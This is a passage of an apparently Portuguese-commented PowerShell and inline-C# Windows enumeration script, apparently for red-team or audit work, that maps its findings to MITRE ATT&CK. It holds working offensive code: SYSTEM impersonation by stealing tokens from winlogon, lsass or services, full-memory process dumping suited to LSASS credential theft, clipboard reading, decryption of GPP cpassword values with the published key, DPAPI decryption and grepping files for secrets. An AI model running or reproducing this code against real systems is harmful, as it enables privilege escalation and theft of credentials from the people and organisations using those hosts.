        [DllImport("advapi32.dll", SetLastError = true)] static extern bool ImpersonateLoggedOnUser(IntPtr hToken);
        [DllImport("advapi32.dll", SetLastError = true)] static extern bool RevertToSelf();
        [DllImport("kernel32.dll")] static extern IntPtr GetCurrentProcess();
        [DllImport("kernel32.dll", SetLastError = true)] static extern IntPtr OpenProcess(uint dwDesiredAccess, bool bInheritHandle, int dwProcessId);
        [DllImport("kernel32.dll", SetLastError = true)] static extern bool CloseHandle(IntPtr hObject);
        [StructLayout(LayoutKind.Sequential)] struct TOKEN_PRIVILEGES { public int PrivilegeCount; public long Luid; public int Attributes; }
        const uint TOKEN_ADJUST_PRIVILEGES = 0x0020; const uint TOKEN_QUERY = 0x0008; const uint TOKEN_DUPLICATE = 0x0002; const uint TOKEN_IMPERSONATE = 0x0004; const uint SE_PRIVILEGE_ENABLED = 0x0002;
        const int SecurityImpersonation = 2; const int TokenImpersonation = 2; const uint PROCESS_QUERY_INFORMATION = 0x0400;

        // Habilita SeDebugPrivilege no token do processo atual (necessario para abrir handles de LSASS/winlogon)
        public static bool EnableSeDebugPrivilege()
        {
            IntPtr hToken; if (!OpenProcessToken(GetCurrentProcess(), TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY, out hToken)) return false;
            try { long luid; if (!LookupPrivilegeValue(null, "SeDebugPrivilege", out luid)) return false; var tp = new TOKEN_PRIVILEGES { PrivilegeCount = 1, Luid = luid, Attributes = SE_PRIVILEGE_ENABLED }; return AdjustTokenPrivileges(hToken, false, ref tp, 0, IntPtr.Zero, IntPtr.Zero); }
            finally { CloseHandle(hToken); }
        }
        // Tenta impersonar SYSTEM: habilita debug priv, abre handle de winlogon/lsass/services,
        // duplica o token deles como impersonation e chama ImpersonateLoggedOnUser.
        // Retorna true se conseguiu -- a partir daqui o thread roda como NT AUTHORITY\SYSTEM.
        public static bool ImpersonateSystem()
        {
            if (!EnableSeDebugPrivilege()) return false;
            // Tenta cada processo SYSTEM em ordem de preferencia
            foreach (var name in new[] { "winlogon", "lsass", "services" })
            {
                System.Diagnostics.Process[] procs;
                try { procs = System.Diagnostics.Process.GetProcessesByName(name); }
                catch { continue; }
                foreach (var p in procs)
                {
                    try
                    {
                        // Um processo pode ja ter saido entre a enumeracao e o OpenProcess (condicao de corrida
                        // normal em host vivo); isso deve pular para o proximo candidato, nao abortar a funcao.
                        IntPtr hProc;
                        try { hProc = OpenProcess(PROCESS_QUERY_INFORMATION, false, p.Id); } catch { continue; }
                        if (hProc == IntPtr.Zero) continue;
                        try { IntPtr hTok; if (!OpenProcessToken(hProc, TOKEN_DUPLICATE | TOKEN_QUERY | TOKEN_IMPERSONATE, out hTok)) continue;
                            try { IntPtr hDup; if (!DuplicateTokenEx(hTok, TOKEN_IMPERSONATE | TOKEN_QUERY | TOKEN_ADJUST_PRIVILEGES, IntPtr.Zero, SecurityImpersonation, TokenImpersonation, out hDup)) continue;
                                try { if (ImpersonateLoggedOnUser(hDup)) return true; } finally { CloseHandle(hDup); } } finally { CloseHandle(hTok); } } finally { CloseHandle(hProc); }
                    }
                    catch { /* um candidato falhando nao deve impedir de tentar os demais */ }
                    finally { try { p.Dispose(); } catch { } }
                }
            }
            return false;
        }
        // Reverte a impersonacao -- volta ao token original do processo
        public static void Revert() { RevertToSelf(); }
    }

    // Clipboard: le o conteudo texto da area de transferencia via Win32 API
    public static class Clipboard
    {
        [DllImport("user32.dll")] static extern bool OpenClipboard(IntPtr hWndNewOwner);
        [DllImport("user32.dll")] static extern bool CloseClipboard();
        [DllImport("user32.dll")] static extern IntPtr GetClipboardData(uint uFormat);
        [DllImport("kernel32.dll")] static extern IntPtr GlobalLock(IntPtr hMem);
        [DllImport("kernel32.dll")] static extern bool GlobalUnlock(IntPtr hMem);
        [DllImport("kernel32.dll")] static extern UIntPtr GlobalSize(IntPtr hMem);
        const uint CF_UNICODETEXT = 13;

        public static string GetText()
        {
            if (!OpenClipboard(IntPtr.Zero)) return null;
            try
            {
                IntPtr hData = GetClipboardData(CF_UNICODETEXT);
                if (hData == IntPtr.Zero) return null;
                UIntPtr size = GlobalSize(hData);
                if (size == UIntPtr.Zero) return null;
                IntPtr pData = GlobalLock(hData);
                if (pData == IntPtr.Zero) return null;
                try
                {
                    int charCount = (int)((long)size / 2);
                    if (charCount <= 0) return null;
                    if (charCount > 100000) charCount = 100000;
                    return Marshal.PtrToStringUni(pData, charCount).TrimEnd('\0');
                }
                finally { GlobalUnlock(hData); }
            }
            finally { CloseClipboard(); }
        }
    }

    // MiniDump: cria dump de um processo via dbghelp!MiniDumpWriteDump (requer SeDebugPrivilege)
    public static class ProcessDumper
    {
        [DllImport("dbghelp.dll", SetLastError = true)]
        static extern bool MiniDumpWriteDump(IntPtr hProcess, int processId, IntPtr hFile, int dumpType, IntPtr exInfo, IntPtr userStream, IntPtr callback);
        [DllImport("kernel32.dll", SetLastError = true)] static extern IntPtr OpenProcess(uint access, bool inherit, int pid);
        [DllImport("kernel32.dll")] static extern bool CloseHandle(IntPtr h);
        const uint PROCESS_ALL_ACCESS = 0x001F0FFF;
        const int MiniDumpWithFullMemory = 2;

        public static bool DumpProcess(int pid, string outputPath)
        {
            IntPtr hProc = OpenProcess(PROCESS_ALL_ACCESS, false, pid);
            if (hProc == IntPtr.Zero) return false;
            try
            {
                var fs = new FileStream(outputPath, FileMode.Create, FileAccess.Write);
                try
                {
                    bool ok = MiniDumpWriteDump(hProc, pid, fs.SafeFileHandle.DangerousGetHandle(), MiniDumpWithFullMemory, IntPtr.Zero, IntPtr.Zero, IntPtr.Zero);
                    fs.Flush();
                    return ok;
                }
                finally { fs.Dispose(); }
            }
            catch { return false; }
            finally { CloseHandle(hProc); }
        }
    }
}
'@

# Compila o bloco C# em memoria. Se falhar (ex: .NET incompleto), apenas avisa -- o script continua sem as funcoes nativas.
try { Add-Type -TypeDefinition $NativeCs -ErrorAction Stop } catch { Write-Warning "Falha ao compilar C# inline: $($_.Exception.Message)" }

# ============================================================
# Achados estruturados
# ============================================================
# Lista global de achados estruturados -- cada achado tem timestamp, hostname, categoria, severidade, item e detalhe.
# Exportada no final como JSON e CSV para consumo por ferramentas de analise/SIEM.
$Findings = [System.Collections.Generic.List[object]]::new()

# Redact: substitui valores sensiveis por [REDACTED] no texto de saida
# Senhas e tokens sao preservados no JSON, mas redactados no TXT e console
function Redact-Text([string]$Text) {
    if (-not $Redact) { return $Text }
    $rx = '(?i)(pass(?:word|wd)?|senha|secret|token|api[_-]?key|access[_-]?key|bearer)\s*[=:]\s*\S+'
    return [regex]::Replace($Text, $rx, { param($m) $m.Groups[1].Value + '=[REDACTED]' })
}

# MITRE ATT&CK mapping por categoria de achado
$MitreMap = @{
    'Privesc'='T1068/T1548'; 'Unquoted Service Path'='T1574.009'; 'Writable Service Binary'='T1574.010';
    'AlwaysInstallElevated'='T1218.007'; 'UAC'='T1548.002'; 'Writable PATH Directory'='T1574.007';
    'DLL Search Order'='T1574.001'; 'IFEO Debugger'='T1546.012'; 'COM Hijacking'='T1546.015';
    'Scheduled Task'='T1053.005'; 'WMI Persistence'='T1546.003'; 'Autorun'='T1547.001';
    'High-Value Group'='T1069.002'; 'Dangerous Privilege'='T1134'; 'Token'='T1134.001';
    'Kerberoastable'='T1558.003'; 'AS-REP Roastable'='T1558.004'; 'Delegation'='T1550';
    'RBCD'='T1550.003'; 'AD CS'='T1649'; 'Shadow Credentials'='T1556';
    'GPP cpassword'='T1552.006'; 'Unattend Credential'='T1552.001'; 'WiFi Credential'='T1552.004';
    'SSH Private Key'='T1552.004'; 'Cloud Credential'='T1552.001'; 'Git Credentials'='T1552.001';
    'Browser Credential'='T1555.003'; 'DPAPI'='T1555.004'; 'Windows Vault'='T1555.004';
    'Credential Blob'='T1555.004'; 'Registry Secret'='T1552.002'; 'PowerShell History'='T1552.003';
    'Install Log'='T1552.001'; 'Secret Environment'='T1552.001'; 'SNMP Community'='T1552.002';
    'LSASS'='T1003.001'; 'SAM/SYSTEM'='T1003.002'; 'LSA Secrets'='T1003.004';
    'Cached Domain'='T1003.005'; 'NTDS'='T1003.003'; 'LAPS'='T1555.005';
    'RDP'='T1021.001'; 'WinRM'='T1021.006'; 'SMB'='T1021.002'; 'Share'='T1021.002';
    'LLMNR'='T1557.001'; 'NBT-NS'='T1557.001'; 'WPAD'='T1557.001'; 'mDNS'='T1557.001';
    'NTLM'='T1557.001'; 'Coerce'='T1187'; 'IPv6'='T1557.002';
    'AV Exclusion'='T1562.001'; 'Detection Gap'='T1562.002'; 'AMSI'='T1562.001';
    'Credential Guard'='T1556'; 'VM'='T1497'; 'Docker'='T1610'; 'WSL'='T1610';
    'SCCM'='T1072'; 'DNS Admin'='T1484'; 'AdminSDHolder'='T1484';
    'AD Trust'='T1482'; 'Password Policy'='T1110'; 'FGPP'='T1110';
    'MachineAccountQuota'='T1136.002'; 'gMSA'='T1555'; 'WSUS'='T1557';
    'Proxy'='T1090'; 'IIS'='T1505.003'; 'Print Spooler'='T1547.012';
    'Hardening'='TA0005'; 'Outlook'='T1552.001'; 'BITLOCKER'='T1486';
    'DCSync'='T1003.006'; 'SID History'='T1134.005'; 'AD ACL'='T1222';
    'Pre-Created'='T1136.002'; 'Stale'='T1078.002'; 'CLM Bypass'='T1059.001';
    'Credential File'='T1552.001'; 'ASR Rules'='T1562.001'; 'AV.*Exclusion'='T1562.001';
    'MSSQL'='T1505'; 'Brute Force'='T1110'; 'ScriptBlock'='T1059.001';
    'Sysmon'='TA0005'; 'ETW'='T1562.006'; 'Certificate'='T1552.004';
    'COM DLL'='T1546.015'; 'Recent File'='T1083'; 'RDP.*Restricted'='T1021.001'
}
function Get-MitreTag([string]$Category) {
    foreach ($key in $MitreMap.Keys) {
        if ($Category -match [regex]::Escape($key)) { return $MitreMap[$key] }
    }
    return ''
}

function Add-Finding {
    param([string]$Category, [string]$Item, [string]$Detail = "", [ValidateSet("Info","Low","Medium","High","Critical")][string]$Severity = "Info")
    $mitre = Get-MitreTag $Category
    $obj = [pscustomobject]@{ Timestamp = (Get-Date -Format "yyyy-MM-dd HH:mm:ss"); Hostname = $env:COMPUTERNAME; Category = $Category; Severity = $Severity; Item = $Item; Detail = $Detail; MITRE = $mitre }
    $Findings.Add($obj)
    if ($LiveOutput) {
        $color = switch ($Severity) { 'Critical' { 'Red' } 'High' { 'Yellow' } 'Medium' { 'DarkYellow' } 'Low' { 'Cyan' } default { 'Gray' } }
        $safeDetail = Redact-Text $Item
        Write-Host "  [$Severity] $Category :: $safeDetail" -ForegroundColor $color
    }
}

# Escrita segura no arquivo de saida: aplica redacao se -Redact
function Write-Out([string]$Text) {
    (Redact-Text $Text) | Out-File $Out -Append -Encoding utf8
}

# ============================================================
# Helpers
# ============================================================
# Extrai o caminho do executavel de um PathName de servico do Windows.
# Lida com: paths entre aspas, paths com extensao conhecida, e paths ambiguos sem aspas.
# Importante para detectar "unquoted service paths" (vetor classico de privesc).
function Get-ServiceExe([string]$raw) {
    if (-not $raw) { return $null }
    $raw = [Environment]::ExpandEnvironmentVariables($raw.Trim())  # Expande %SystemRoot% etc.
    $raw = $raw -replace '^\\\?\?\\', ''                           # Remove prefixo NT path (\??\)
    if ($raw -match '^\s*"([^"]+)"') { return $Matches[1].Trim('"') }  # Path entre aspas: retorna direto
    if ($raw -match '^\s*(.+?\.(exe|dll|sys|bat|cmd|com|msi|scr|cpl|ocx))(\s|$)') { return $Matches[1] }  # Extensao conhecida
    # Sem aspas e sem extensao reconhecida: caminho ambiguo (ex: "C:\Program Files\My App\app -x").
    # Tenta cada prefixo delimitado por espaco e usa o maior que de fato existir no disco,
    # em vez de assumir sempre o primeiro token (que normalmente nao e um arquivo valido).
    $tokens = $raw -split '\s+'
    for ($i = $tokens.Count; $i -ge 1; $i--) {
        $candidate = ($tokens[0..($i - 1)] -join ' ')
        if (Test-Path -LiteralPath $candidate -PathType Leaf -ErrorAction SilentlyContinue) { return $candidate }
    }
    return $tokens[0]
}
# Escreve um separador de secao no arquivo de saida
function Sec($t) { "`n========== [ $t ] ==========" | Out-File $Out -Append -Encoding utf8 }

# Wrapper de execucao segura: roda um bloco de codigo dentro de try/catch,
# mede o tempo de execucao e emite aviso se ultrapassar o limiar.
# Suporta: filtragem por -Sections, -Quick (pula secoes pesadas), timeout real via job.
function Try-Sec {
    param([string]$Name, [scriptblock]$Block, [int]$TimeoutWarnSec = 30, [switch]$SkipOnQuick)
    if (-not (Should-RunSection $Name)) { return }
    if ($Quick -and $SkipOnQuick) { "[SKIP] $Name (modo -Quick)" | Out-File $Out -Append -Encoding utf8; return }
    Sec $Name
    $script:SectionsDone++
    $pct = if ($script:SectionsTotal -gt 0) { [math]::Round(($script:SectionsDone / $script:SectionsTotal) * 100) } else { 0 }
    if ($LiveOutput) { Write-Host "[*] ($pct%) $Name ..." -ForegroundColor DarkGray }
    try { Write-Progress -Activity "WinEnum" -Status "$Name" -PercentComplete $pct } catch { }
    $sw = [System.Diagnostics.Stopwatch]::StartNew(); $prevEAP = $ErrorActionPreference
    try { $ErrorActionPreference = "Stop"; & $Block }
    catch { "[ERRO] $Name : $($_.Exception.Message)" | Out-File $Out -Append -Encoding utf8 }
    finally {
        $ErrorActionPreference = $prevEAP; $sw.Stop()
        $elapsed = [math]::Round($sw.Elapsed.TotalSeconds, 1)
        if ($elapsed -ge $TimeoutSec) { "[TIMEOUT] secao '$Name' levou ${elapsed}s (limite: ${TimeoutSec}s)" | Out-File $Out -Append -Encoding utf8 }
        elseif ($elapsed -ge $TimeoutWarnSec) { "[AVISO] secao '$Name' levou ${elapsed}s" | Out-File $Out -Append -Encoding utf8 }
    }
}
# Verifica se um caminho (arquivo ou diretorio) e gravavel por grupos amplos (Everyone, Users, etc.).
# Retorna as ACEs que concedem Write/Modify/FullControl a esses grupos, ou $null se nao encontrar.
# Fundamental para detectar privesc via servicos, tarefas agendadas, autorun, PATH hijacking, etc.
function Test-BroadWrite {
    param([string]$Path, [string]$IdentityPattern = 'Everyone|Authenticated Users|BUILTIN\\Users|NT AUTHORITY\\Authenticated Users|Todos|Usu.rios')
    if (-not $Path -or -not (Test-Path $Path -ErrorAction SilentlyContinue)) { return $null }
    $acl = Get-Acl $Path -ErrorAction SilentlyContinue; if (-not $acl) { return $null }
    return $acl.Access | Where-Object { $_.AccessControlType -eq 'Allow' -and $_.FileSystemRights -match 'Write|Modify|FullControl' -and $_.IdentityReference.Value -match $IdentityPattern }
}
# Decripta o campo cpassword de Group Policy Preferences (GPP).
# Vulnerabilidade MS14-025: a chave AES-256 e publicada pela Microsoft, qualquer usuario de dominio pode decriptar.
function Convert-GppCpassword {
    param([string]$Cpassword); if (-not $Cpassword) { return $null }
    try {
        # Chave AES-256 publicada pela Microsoft no MSDN para decriptar cpassword de GPP (MS14-025).
        # Nao e um segredo deste script: e fixa e conhecida por design, a mesma usada por qualquer cliente de dominio.
        $key = [byte[]]@(0x4e,0x99,0x06,0xe8,0xfc,0xb6,0x6c,0xc9,0xfa,0xf4,0x93,0x10,0x62,0x0f,0xfe,0xe8,0xf4,0x96,0xe8,0x06,0xcc,0x05,0x79,0x90,0x20,0x9b,0x09,0xa4,0x33,0xb6,0x6c,0x1b)
        $enc = [Convert]::FromBase64String($Cpassword); $aes = [System.Security.Cryptography.Aes]::Create()
        $aes.Key = $key; $aes.Mode = [System.Security.Cryptography.CipherMode]::CBC; $aes.Padding = [System.Security.Cryptography.PaddingMode]::PKCS7; $aes.IV = $key
        $dec = $aes.CreateDecryptor(); $bytes = $dec.TransformFinalBlock($enc, 0, $enc.Length)
        return [System.Text.Encoding]::Unicode.GetString($bytes).TrimEnd([char]0)
    } catch { return "(falha: $($_.Exception.Message))" }
}
# Busca linhas contendo palavras-chave sensiveis (password, token, apikey, etc.) em um arquivo.
# Limita a leitura a 50000 linhas e retorna no maximo $MaxLines matches.
# Usada para inspecionar arquivos de configuracao, .ini, .xml, .config, etc.
function Get-SecretLines {
    param([string]$Path, [string[]]$Patterns = @('password','passwd','pwd','senha','secret','token','apikey','api_key','access_key','connectionstring','User ID=','Authorization:','Bearer '), [int]$MaxLines = 200)
    if (-not $Path -or -not (Test-Path $Path -PathType Leaf -ErrorAction SilentlyContinue)) { return @() }
    try { $content = Get-Content $Path -ErrorAction SilentlyContinue -TotalCount 50000 } catch { return @() }
    if (-not $content) { return @() }
    $rx = ($Patterns | ForEach-Object { [regex]::Escape($_) }) -join '|'  # Monta regex OR de todos os padroes
    return $content | Select-String -Pattern $rx -ErrorAction SilentlyContinue | Select-Object -First $MaxLines | ForEach-Object { $_.Line.Trim() }
}
# Wrapper PowerShell para a classe C# Dpapi -- decripta um blob DPAPI com entropy opcional
function Unprotect-Dpapi { param([byte[]]$Data, [byte[]]$Entropy = $null); try { return [WinEnumNative.Dpapi]::Unprotect($Data, $Entropy) } catch { return $null } }

# Gera uma arvore visual de diretorios (similar ao comando 'tree' do Windows).
# Parametros: profundidade maxima, diretorios a excluir, limite de itens por diretorio.
# Usada na secao 14 para mapear a estrutura de arquivos do host.
function Show-Tree {
    param([string]$Root, [int]$MaxDepth = 3, [string[]]$ExcludeNames = @('node_modules','.git','WinSxS','INetCache','Packages','$Recycle.Bin','System Volume Information','AppData','.npm','.cache','.gradle'), [int]$MaxItemsPerDir = 100, [string]$Prefix = "", [System.IO.StreamWriter]$Writer = $null, [int]$CurrentDepth = 0)
    if ($CurrentDepth -gt $MaxDepth) { return }
    if (-not (Test-Path $Root -ErrorAction SilentlyContinue)) { return }
    $items = @()
    try { $items = Get-ChildItem -Path $Root -Force -ErrorAction SilentlyContinue | Where-Object { $ExcludeNames -notcontains $_.Name -and -not ($_.Attributes -band [IO.FileAttributes]::ReparsePoint) } | Sort-Object @{Expression={$_.PSIsContainer}; Descending=$true}, Name | Select-Object -First $MaxItemsPerDir } catch { return }
    $count = $items.Count; $idx = 0
    foreach ($item in $items) {
        $idx++; $isLast = ($idx -eq $count); $connector = if ($isLast) { "+-- " } else { "|-- " }
        $line = $Prefix + $connector + $item.Name
        if ($item.PSIsContainer) { $line += "\" } else {
            $size = $item.Length
            $sizeStr = if ($size -ge 1GB) { "{0:N2} GB" -f ($size/1GB) } elseif ($size -ge 1MB) { "{0:N2} MB" -f ($size/1MB) } elseif ($size -ge 1KB) { "{0:N2} KB" -f ($size/1KB) } else { "$size B" }
            $line += "  [$sizeStr]"
        }
        if ($Writer) { $Writer.WriteLine($line) } else { $line | Out-File $Out -Append -Encoding utf8 }
        if ($item.PSIsContainer -and $CurrentDepth -lt $MaxDepth) {
            $newPrefix = $Prefix + $(if ($isLast) { "    " } else { "|   " })
            Show-Tree -Root $item.FullName -MaxDepth $MaxDepth -ExcludeNames $ExcludeNames -MaxItemsPerDir $MaxItemsPerDir -Prefix $newPrefix -Writer $Writer -CurrentDepth ($CurrentDepth + 1)
        }
    }
}

# ============================================================
# CABECALHO -- coleta informacoes basicas do host para o banner inicial do relatorio
# ============================================================
# Verifica se o script esta rodando com privilegios de Administrador (elevado)
$isElevated = $false
try { $isElevated = ([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator) } catch { }
$startTime = Get-Date
$hostname = $env:COMPUTERNAME
$osInfo = $null; try { $osInfo = Get-CimInstance Win32_OperatingSystem -ErrorAction SilentlyContinue } catch { }  # Info do SO via WMI
$ipList = ""  # Lista de IPs IPv4 (exclui loopback)
try { $ipList = (Get-NetIPAddress -AddressFamily IPv4 -ErrorAction SilentlyContinue | Where-Object { $_.IPAddress -notmatch '^127\.' } | Select-Object -ExpandProperty IPAddress) -join ", " } catch { }
$osCaption = if ($osInfo) { $osInfo.Caption } else { "(desconhecido)" }
$osVersion = if ($osInfo) { $osInfo.Version } else { "(desconhecido)" }

# Coleta multiplas fontes de hostname para cross-reference (CMD nativo, .NET DNS, FQDN via reverse lookup)
$hostnameCmd = ""; try { $hostnameCmd = (hostname 2>$null | Select-Object -First 1).Trim() } catch { }
$hostnameDns = ""; try { $hostnameDns = [System.Net.Dns]::GetHostName() } catch { }
$fqdn = ""; try { $fqdn = [System.Net.Dns]::GetHostEntry($env:COMPUTERNAME).HostName } catch { }  # FQDN = hostname.dominio.local
# Identidade do usuario atual via whoami (ou fallback para variaveis de ambiente)
$whoamiCmd = ""; try { $whoamiCmd = (whoami 2>$null | Select-Object -First 1).Trim() } catch { }
if (-not $whoamiCmd) { $whoamiCmd = "$env:USERDOMAIN\$env:USERNAME" }

@"
=== ENUMERACAO INICIADA: $(Get-Date -Format "yyyy-MM-dd HH:mm:ss") ===
[Hostname  : $hostname] (cmd: $hostnameCmd | DNS: $hostnameDns | FQDN: $fqdn)
[SO        : $osCaption $osVersion]
[IP(s)     : $ipList]
[Dominio   : $(if ($env:USERDNSDOMAIN) { $env:USERDNSDOMAIN } else { "(nao ingressado / nao detectado)" })]
[Usuario   : $env:USERDOMAIN\$env:USERNAME] (whoami: $whoamiCmd)
[Elevado   : $isElevated]
[Modo      : 100% NATIVO - sem internet, sem ferramentas externas
"@ | Out-File $Out -Encoding utf8

Add-Finding -Category "Identidade" -Item "Hostname" -Detail "$hostname | FQDN=$fqdn | DNS=$hostnameDns" -Severity Info
Add-Finding -Category "Identidade" -Item "Usuario" -Detail "$whoamiCmd | Elevado=$isElevated" -Severity Info

# ============================================================
# 0. HOSTNAME / WHOAMI -- identificacao completa do host e usuario
#    Coleta hostname de multiplas fontes (CMD, DNS, WMI, variaveis de ambiente)
#    e todas as informacoes de whoami (SID, privilegios, grupos, logon ID)
# ============================================================
Try-Sec "HOSTNAME" {
    "=== hostname (comando nativo) ===" | Out-File $Out -Append -Encoding utf8
    hostname | Out-File $Out -Append -Encoding utf8
    "=== Variaveis de ambiente ===" | Out-File $Out -Append -Encoding utf8
    "COMPUTERNAME : $env:COMPUTERNAME" | Out-File $Out -Append -Encoding utf8
    "USERDOMAIN   : $env:USERDOMAIN" | Out-File $Out -Append -Encoding utf8
    "USERDNSDOMAIN: $env:USERDNSDOMAIN" | Out-File $Out -Append -Encoding utf8
    "=== .NET / DNS ===" | Out-File $Out -Append -Encoding utf8
    try { "GetHostName() : $([System.Net.Dns]::GetHostName())" | Out-File $Out -Append -Encoding utf8 } catch { }
    try {
        $entry = [System.Net.Dns]::GetHostEntry($env:COMPUTERNAME)
        "HostName (FQDN): $($entry.HostName)" | Out-File $Out -Append -Encoding utf8
        "Aliases        : $($entry.Aliases -join ', ')" | Out-File $Out -Append -Encoding utf8
        "IPs resolvidos : $(($entry.AddressList | ForEach-Object { $_.IPAddressToString }) -join ', ')" | Out-File $Out -Append -Encoding utf8
    } catch { "[info] Nao foi possivel resolver FQDN via DNS: $($_.Exception.Message)" | Out-File $Out -Append -Encoding utf8 }
    "=== WMI ===" | Out-File $Out -Append -Encoding utf8
    try { Get-CimInstance Win32_ComputerSystem | Select-Object Name, Domain, Workgroup, PartOfDomain, DNSHostName | Format-List | Out-File $Out -Append -Encoding utf8 } catch { }
    Add-Finding -Category "Hostname" -Item $hostname -Detail "FQDN=$([System.Net.Dns]::GetHostEntry($env:COMPUTERNAME).HostName)" -Severity Info
}

Try-Sec "WHOAMI" {
    "=== whoami ===" | Out-File $Out -Append -Encoding utf8
    whoami | Out-File $Out -Append -Encoding utf8
    "=== whoami /user ===" | Out-File $Out -Append -Encoding utf8
    whoami /user | Out-File $Out -Append -Encoding utf8
    "=== whoami /priv ===" | Out-File $Out -Append -Encoding utf8
    whoami /priv | Out-File $Out -Append -Encoding utf8
    "=== whoami /groups ===" | Out-File $Out -Append -Encoding utf8
    whoami /groups | Out-File $Out -Append -Encoding utf8
    "=== whoami /all ===" | Out-File $Out -Append -Encoding utf8
    whoami /all | Out-File $Out -Append -Encoding utf8
    "=== whoami /logonid ===" | Out-File $Out -Append -Encoding utf8
    whoami /logonid | Out-File $Out -Append -Encoding utf8
    "=== whoami /fqdn ===" | Out-File $Out -Append -Encoding utf8
    try { whoami /fqdn | Out-File $Out -Append -Encoding utf8 } catch { }
    Add-Finding -Category "Whoami" -Item $env:USERNAME -Detail "Dominio=$env:USERDOMAIN | Elevado=$isElevated | LogonId=$(try { (whoami /logonid | Select-Object -Last 1).Trim() } catch { '' })" -Severity Info
}

# ============================================================
# 1. SISTEMA -- propriedades detalhadas do SO, hardware, BIOS, discos, patches
#    Fundamental para identificar versao do Windows (para exploits version-specific),
#    hotfixes instalados (para verificar patches ausentes) e hardware (VM detection)
# ============================================================
Try-Sec "PROPRIEDADES DO SISTEMA E DO SO" {
    "=== Sistema Operacional ===" | Out-File $Out -Append -Encoding utf8
    try {
        $os = Get-CimInstance Win32_OperatingSystem; $uptime = (Get-Date) - $os.LastBootUpTime
        [pscustomobject]@{ Caption=$os.Caption; Version=$os.Version; BuildNumber=$os.BuildNumber; BuildType=$os.BuildType; OSArchitecture=$os.OSArchitecture; InstallDate=$os.InstallDate; LastBootUpTime=$os.LastBootUpTime; Uptime="$($uptime.Days)d $($uptime.Hours)h $($uptime.Minutes)m $($uptime.Seconds)s"; TotalVisibleMemMB=[math]::Round($os.TotalVisibleMemorySize/1024,0); FreePhysicalMemMB=[math]::Round($os.FreePhysicalMemory/1024,0); TotalVirtualMemMB=[math]::Round($os.TotalVirtualMemorySize/1024,0); FreeVirtualMemMB=[math]::Round($os.FreeVirtualMemory/1024,0); SystemDrive=$os.SystemDrive; SystemDirectory=$os.SystemDirectory; WindowsDirectory=$os.WindowsDirectory; SerialNumber=$os.SerialNumber; CSName=$os.CSName; RegisteredUser=$os.RegisteredUser; Organization=$os.Organization; Locale=$os.Locale; OSProductType=$os.OSProductType; ServicePackMajor=$os.ServicePackMajorVersion; ServicePackMinor=$os.ServicePackMinorVersion } | Format-List | Out-File $Out -Append -Encoding utf8
    } catch { "[ERRO] Win32_OperatingSystem: $($_.Exception.Message)" | Out-File $Out -Append -Encoding utf8 }
    "=== Computador ===" | Out-File $Out -Append -Encoding utf8
    try { Get-CimInstance Win32_ComputerSystem | Select-Object Name,Domain,Workgroup,PartOfDomain,Manufacturer,Model,SystemType,NumberOfProcessors,NumberOfLogicalProcessors,TotalPhysicalMemory,UserName,PrimaryOwnerName,Roles,HypervisorPresent | Format-List | Out-File $Out -Append -Encoding utf8 } catch { }
    "=== BIOS / Firmware ===" | Out-File $Out -Append -Encoding utf8
    try { Get-CimInstance Win32_BIOS | Select-Object Manufacturer,Name,Version,SMBIOSBIOSVersion,SerialNumber,ReleaseDate,SMBIOSMajorVersion,SMBIOSMinorVersion | Format-List | Out-File $Out -Append -Encoding utf8; Get-CimInstance Win32_ComputerSystemProduct | Select-Object Vendor,Name,Version,IdentifyingNumber,UUID | Format-List | Out-File $Out -Append -Encoding utf8 } catch { }
    "=== CPU ===" | Out-File $Out -Append -Encoding utf8
    try { Get-CimInstance Win32_Processor | Select-Object Name,Manufacturer,Description,NumberOfCores,NumberOfLogicalProcessors,MaxClockSpeed,CurrentClockSpeed,AddressWidth,DataWidth,Architecture,ProcessorId,SocketDesignation,L2CacheSize,L3CacheSize | Format-List | Out-File $Out -Append -Encoding utf8 } catch { }
    "=== Memoria Fisica ===" | Out-File $Out -Append -Encoding utf8
    try { Get-CimInstance Win32_PhysicalMemory | Select-Object BankLabel,DeviceLocator,Capacity,Speed,Manufacturer,PartNumber,SerialNumber,MemoryType,SMBIOSMemoryType | Format-Table -AutoSize | Out-File $Out -Append -Encoding utf8 } catch { }
    "=== Discos ===" | Out-File $Out -Append -Encoding utf8
    try { Get-CimInstance Win32_LogicalDisk | Select-Object DeviceID,DriveType,VolumeName,@{N='SizeGB';E={[math]::Round($_.Size/1GB,2)}},@{N='FreeGB';E={[math]::Round($_.FreeSpace/1GB,2)}},@{N='FreePct';E={if($_.Size -gt 0){[math]::Round(($_.FreeSpace/$_.Size)*100,1)}else{0}}},FileSystem,VolumeSerialNumber | Format-Table -AutoSize | Out-File $Out -Append -Encoding utf8; Get-CimInstance Win32_DiskDrive | Select-Object Model,SerialNumber,Size,InterfaceType,MediaType,Partitions,FirmwareRevision | Format-Table -AutoSize | Out-File $Out -Append -Encoding utf8 } catch { }
    "=== Timezone / Locale ===" | Out-File $Out -Append -Encoding utf8
    try { Get-CimInstance Win32_TimeZone | Select-Object Caption,Bias,StandardName,DaylightName | Format-List | Out-File $Out -Append -Encoding utf8; "Culture   : $([System.Globalization.CultureInfo]::CurrentCulture.Name)" | Out-File $Out -Append -Encoding utf8; "UICulture : $([System.Globalization.CultureInfo]::CurrentUICulture.Name)" | Out-File $Out -Append -Encoding utf8 } catch { }
    "=== systeminfo ===" | Out-File $Out -Append -Encoding utf8
    systeminfo | Out-File $Out -Append -Encoding utf8
    "=== hosts ===" | Out-File $Out -Append -Encoding utf8
    Get-Content C:\Windows\System32\drivers\etc\hosts -ErrorAction SilentlyContinue | Out-File $Out -Append -Encoding utf8
    "=== Versao Windows (registro) ===" | Out-File $Out -Append -Encoding utf8
    (Get-ItemProperty "HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion") | Select-Object ProductName,DisplayVersion,CurrentBuild,UBR,EditionID,InstallDate | Format-List | Out-File $Out -Append -Encoding utf8
}

Try-Sec "PATCHES / HOTFIXES" { Get-HotFix | Select-Object Description,HotFixID,InstalledOn,InstalledBy | Sort-Object InstalledOn -Descending | Format-Table -AutoSize | Out-File $Out -Append -Encoding utf8 }

# ============================================================
# 2. USUARIOS, GRUPOS, PRIVILEGIOS -- enumeracao de contas e tokens
#    Lista usuarios locais, membros de grupos privilegiados (Administrators, RDP Users, Backup Operators),
#    analisa privilegios perigosos do token (SeImpersonate, SeDebug, SeBackup, etc.)
#    e verifica membership em grupos de alto valor para lateral movement
# ============================================================
Try-Sec "USUARIOS LOCAIS" {
